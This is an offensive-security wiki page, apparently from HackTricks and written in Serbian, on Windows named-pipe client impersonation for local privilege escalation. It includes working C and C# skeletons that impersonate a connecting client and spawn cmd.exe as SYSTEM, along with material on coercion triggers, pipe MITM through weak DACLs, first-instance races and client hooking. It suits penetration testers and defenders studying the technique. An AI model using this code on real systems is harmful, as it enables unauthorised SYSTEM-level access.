# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Imitiranje klijenta imenovanog kanala

{{#include ../../banners/hacktricks-training.md}}

Имперсонација клијента именоване цеви је механизам за локално повећање привилегија који омогућава нити сервера именоване цеви да преузме безбедносни контекст клијента који се на њу повеже. У пракси, нападач који може да покрене код са привилегијом SeImpersonatePrivilege може да наведе привилегованог клијента (нпр. SYSTEM услугу) да се повеже на цев под контролом нападача и позове ImpersonateNamedPipeClient, дуплира резултујући токен у примарни токен и покрене процес у име клијента (често NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Ова страница се бави основном техником. За експлоатационе ланце од почетка до краја који приморавају SYSTEM да се повеже на вашу цев, погледајте странице о породицама Potato наведене у наставку.

## <span class="translation-source-anchor" id="tldr"></span>Ukratko
- Направите именовану цев: \\.\pipe\<random> и сачекајте везу.
- Наведите привилеговану компоненту да се повеже на њу (spooler/DCOM/EFSRPC/итд.).
- Прочитајте најмање једну поруку из цеви, а затим позовите ImpersonateNamedPipeClient.
- Отворите токен за имперсонацију из тренутне нити, позовите DuplicateTokenEx(TokenPrimary), а затим CreateProcessWithTokenW/CreateProcessAsUser да бисте покренули SYSTEM процес.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Захтеви и кључни API-ји
- Привилегије које су обично потребне процесу/нити која позива:
  - SeImpersonatePrivilege за успешну имперсонацију клијента који се повезује и коришћење функције CreateProcessWithTokenW.
  - Друга могућност је да после имперсонације налога SYSTEM користите CreateProcessAsUser, за шта могу бити потребне привилегије SeAssignPrimaryTokenPrivilege и SeIncreaseQuotaPrivilege (оне су обезбеђене када имперсонирате SYSTEM).
- Основни API-ји који се користе:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (пре имперсонације морате прочитати најмање једну поруку)
  - ImpersonateNamedPipeClient и RevertToSelf
  - Отвори токен нити, дуплирај токен (примарни токен)
  - CreateProcessWithTokenW или CreateProcessAsUser
- Ниво имперсонације: да би могао да обавља корисне локалне радње, клијент мора да дозволи SecurityImpersonation (подразумевано за многе локалне RPC клијенте и клијенте именованих цеви). Клијенти могу да га ограниче помоћу SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION приликом отварања цеви.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Минимални Win32 ток рада (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Ако ImpersonateNamedPipeClient врати ERROR_CANNOT_IMPERSONATE (1368), уверите се да сте претходно читали из цеви и да клијент није ограничио имперсонацију на ниво Identification.
- Препоручује се DuplicateTokenEx са SecurityImpersonation и TokenPrimary да бисте направили примарни токен погодан за покретање процеса.

## <span class="translation-source-anchor" id="net-quick-example"></span>Kratak primer u .NET-u
U .NET-u, NamedPipeServerStream može da se impersonira pomoću RunAsClient. Kada se impersonacija uspostavi, duplicirajte token niti i kreirajte proces.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Uobičajeni okidači/prisiljavanje sistema SYSTEM da se poveže na vašu cev
Ove tehnike primoravaju privilegovane servise da se povežu na vašu imenovanu cev, kako biste mogli da ih impersonirate:
- RPC okidač za Print Spooler (PrintSpoofer)
- Varijante aktivacije DCOM-a/refleksije NTLM-a (RoguePotato/JuicyPotato[NG], GodPotato)
- EFSRPC cevi (EfsPotato/SharpEfsPotato)

Detaljnu upotrebu i informacije o kompatibilnosti pogledajte ovde:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Ako vam je potreban kompletan primer pravljenja cevi i impersoniranja radi pokretanja procesa sa privilegijama SYSTEM-a pomoću okidača servisa, pogledajte:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Zloupotreba imenovanih cevi za IPC i MITM (ACL-ovi, trke za prvu instancu, presretanje klijenta)

Kada privilegovani servis i proces sa niskim privilegijama komuniciraju preko `\\.\pipe\...`, tretirajte cev kao svaku drugu nepouzdanu IPC granicu. Pored klasične impersonacije na strani servera, slabi ACL-ovi cevi, nebezbedne zastavice pri kreiranju i odluke klijentske strane o poverenju mogu postati načini za lokalno podizanje privilegija.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Najpre popišite potencijalne cevi
- Brzo izlistajte cevi iz PowerShell-a: `Get-ChildItem \\.\pipe\`
- Sysinternals `pipelist64.exe` je koristan za uočavanje broja instanci i cevi sa jednom instancom.
- Dajte prednost imenima koja koriste servisi pokrenuti kao `SYSTEM`, naročito pomoćni programi, programi za ažuriranje, pokretači i posrednici korisničkog interfejsa.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM preko permisivnih DACL-ova i dodatnih instanci cevi
- Svaki proces koji može da komunicira sa privilegovanim serverom već može da ispituje njegov protokol i traži privilegovane operacije.<sup>[[7]](#references)</sup>
- Zanimljiviji je slučaj kada DACL dodeljuje `FILE_GENERIC_WRITE`/`GENERIC_WRITE` nad objektom cevi. Kod imenovanih cevi to implicitno obuhvata i `FILE_CREATE_PIPE_INSTANCE` (`FILE_APPEND_DATA` deli isti bit), pa napadač može da kreira drugu instancu servera sa istim imenom.
- Pošto se instance povezuju FIFO redosledom, instance koje je kreirao napadač i legitimne instance mogu da se smenjuju: kreirajte lažnu instancu pomoću `CreateNamedPipe`, zatim otvorite cev sa istim imenom pomoću `CreateFile` i sačekajte da se stvarni klijent poveže sa lažnom instancom servera.
- Rezultat: posmatrajte, menjajte, prosleđujte ili desinhronizujte privilegovani IPC, bez potrebe da preuzmete kontrolu nad originalnim serverskim procesom.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Trka za prvu instancu kod deskriptora bezbednosti cevi
- `lpSecurityAttributes` definiše DACL samo kada se kreira prva instanca cevi sa datim imenom.<sup>[[4]](#references)[[7]](#references)</sup>
- Ako se privilegovani servis pokrene kasno i ne koristi `FILE_FLAG_FIRST_PIPE_INSTANCE`, napadač može unapred da kreira cev sa permisivnim DACL-om, a zatim da sačeka da servis kreira dodatne instance u bezbednosnom kontekstu koji je odredio napadač.
- Тиме се покретање сервиса претвара у трку: први заузмите инстанцу, а затим се повежите на касније клијенте или извршите MITM напад на њих помоћу ослабљене ACL листе.
- Мера заштите за браниоце и важна ставка за проверу нападачима: проверите да ли `CreateNamedPipe(..., dwOpenMode, ...)` садржи `FILE_FLAG_FIRST_PIPE_INSTANCE`. Ако не садржи, испитајте да ли је могуће унапред креирати канал пре покретања сервиса.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>Провере PID-а и потписа служе за ојачавање заштите, али не представљају безбедносну границу
- Неки производи покушавају да ограниче приступ провером вредности `GetNamedPipeClientProcessId`, путање до извршне датотеке процеса или Authenticode потписника клијента који се повезује.<sup>[[7]](#references)</sup>
- Ово помаже само док не убризгате код у легитимног клијента: кад уђете у поуздани процес, добијате исти контекст PID-а, слике процеса и потписа који сервер очекује.
- Код апликација са одвојеним радним површинама, инструментовање UI или помоћног процеса са ниским привилегијама често је лакше него директан напад на сервис `SYSTEM`.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Закачите се на клијента у складу са његовим I/O моделом
- Синхрони I/O: пресретните `NtWriteFile` пре него што системски позив преузме бафер, а `NtReadFile` проверите или измените након што се позив врати.<sup>[[7]](#references)</sup>
- Преклопљени I/O: сачувајте вредности `OVERLAPPED`/`IoStatusBlock` забележене у `NtReadFile`, а затим прегледајте бафер након што се доврши `GetOverlappedResult` или одговарајуће чекање.
- Портови за довршавање: `GetQueuedCompletionStatus` стиже до `NtRemoveIoCompletion`; враћени `ApcContext` упућује на `OVERLAPPED` коришћен при изворном читању, што је права тачка за проналажење сада попуњеног бафера.
- Рутине за довршавање (`ReadFileEx`): повратни позив за довршавање испоручује се као APC. Ако желите да мењате враћене податке или убацујете синтетичке одговоре, закачите се на стварну рутину за довршавање, а за прилагођено убацивање користите `QueueUserAPC` диспечер са једним аргументом који реконструише три очекивана аргумента рутине.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Напомене о алатима
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) проксира саобраћај именованих канала преко убризгане помоћне DLL библиотеке и нуди радни ток налик Burp-у за уређивање и поновно пуштање захтева.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) користи приступ заснован на Frida-и и усредсређује се на закачињање на `NtReadFile`/`NtWriteFile` и горе описане асинхроне механизме и тачке довршавања, а затим прослеђује саобраћај у радни ток за уређивање заснован на WebSocket-у.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Оперативна разматрања
- Именовани канали имају малу латенцију; дуге паузе док уређујете бафере могу да доведу до застоја крхких сервиса.<sup>[[7]](#references)</sup>
- Клијентима који користе преклопљени I/O, портове за довршавање или APC потребне су другачије тачке закачињања него код једноставних преусмеравања функција `ReadFile`/`WriteFile`.
- Убризгавање кода у поуздани клијент лако се уочава и углавном је најбоље ограничити на развој експлоата, обрнуту анализу протокола или фази тестирање у локалној лабораторији.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Решавање проблема и могуће замке
- Морате да прочитате бар једну поруку из канала пре него што позовете ImpersonateNamedPipeClient; у супротном ћете добити ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Ако се клијент повеже са SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, сервер не може у потпуности да преузме његов идентитет; проверите ниво имперсонације токена помоћу функције GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- Функција CreateProcessWithTokenW захтева привилегију SeImpersonatePrivilege за позиваоца. Ако не успе са грешком ERROR_PRIVILEGE_NOT_HELD (1314), употребите CreateProcessAsUser након што сте већ преузели идентитет SYSTEM-а.
- Ако ојачавате заштиту именованог канала, уверите се да његов безбедносни дескриптор дозвољава циљном сервису да се повеже; подразумевано су канали у \\.\pipe доступни у складу са DACL листом сервера.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Windows: документација за ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: ескалација привилегија путем именованих цеви у Windows-у](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: безбедност и права приступа именованим цевима](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: функција CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: сервер именованих цеви који користи рутине за довршавање](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – алат за проксирање именованих цеви у Windows-у](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: пресретање именованих цеви у Windows-у](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: to_nije_cev](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
